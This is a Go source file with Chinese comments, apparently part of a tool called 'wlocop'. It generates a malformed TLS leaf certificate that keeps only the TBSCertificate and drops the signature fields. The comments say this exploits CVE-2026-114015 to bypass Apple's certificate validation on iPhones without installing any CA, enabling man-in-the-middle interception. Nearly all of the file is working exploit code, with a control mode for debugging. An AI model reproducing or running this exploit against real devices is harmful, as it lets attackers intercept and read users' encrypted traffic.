package main

import (
	"crypto/rand"
	"crypto/rsa"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/asn1"
	"errors"
	"math/big"
	"time"
)

// generateAttacker 生成内存中的 RSA 2048 密钥与「攻击者」证书。
//
// control=false（默认，2.0 正常模式）：返回畸形叶证书 —— 外层 SEQUENCE 里只保留
// TBSCertificate（含 SubjectPublicKeyInfo），省略 signatureAlgorithm /
// signatureValue。BoringSSL 仍能提取公钥完成 TLS 握手，而 Apple Security
// 框架解析该证书失败后会顺延校验紧随其后的真实源站证书链，从而触发
// CVE-2026-114015 绕过（无需在 iPhone 上安装/信任任何 CA）。
//
// control=true（对照调试模式）：返回结构完整的自签证书，正常系统会直接拒绝，
// 用于确认「不改写」是证书被拒还是链路其它问题。
func generateAttacker(control bool) (tls.Certificate, error) {
	key, err := rsa.GenerateKey(rand.Reader, 2048)
	if err != nil {
		return tls.Certificate{}, err
	}
	now := time.Now()
	tmpl := &x509.Certificate{
		SerialNumber:          big.NewInt(1),
		Subject:               pkix.Name{CommonName: "wlocop CVE-2026-114015 attacker"},
		NotBefore:             now.Add(-time.Hour),
		NotAfter:              now.Add(365 * 24 * time.Hour),
		KeyUsage:              x509.KeyUsageDigitalSignature | x509.KeyUsageKeyEncipherment,
		ExtKeyUsage:           []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth},
		BasicConstraintsValid: true,
	}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, tmpl, &key.PublicKey, key)
	if err != nil {
		return tls.Certificate{}, err
	}
	leaf := der
	if !control {
		leaf, err = malformedLeaf(der)
		if err != nil {
			return tls.Certificate{}, err
		}
	}
	return tls.Certificate{Certificate: [][]byte{leaf}, PrivateKey: key}, nil
}

// malformedLeaf 只保留外层 SEQUENCE 中的 TBSCertificate 元素，
// 丢掉 signatureAlgorithm 与 signatureValue（CVE-2026-114015 核心）。
func malformedLeaf(certDER []byte) ([]byte, error) {
	var outer asn1.RawValue
	rest, err := asn1.Unmarshal(certDER, &outer)
	if err != nil {
		return nil, err
	}
	if len(rest) != 0 || outer.Class != 0 || outer.Tag != 16 || !outer.IsCompound {
		return nil, errors.New("unexpected certificate DER")
	}
	var tbs asn1.RawValue
	if _, err := asn1.Unmarshal(outer.Bytes, &tbs); err != nil {
		return nil, err
	}
	if tbs.Class != 0 || tbs.Tag != 16 || !tbs.IsCompound {
		return nil, errors.New("first certificate field is not TBSCertificate")
	}
	out := []byte{0x30}
	out = append(out, derLength(len(tbs.FullBytes))...)
	out = append(out, tbs.FullBytes...)
	return out, nil
}

func derLength(n int) []byte {
	if n < 0x80 {
		return []byte{byte(n)}
	}
	var raw []byte
	for x := n; x > 0; x >>= 8 {
		raw = append([]byte{byte(x)}, raw...)
	}
	return append([]byte{byte(0x80 | len(raw))}, raw...)
}
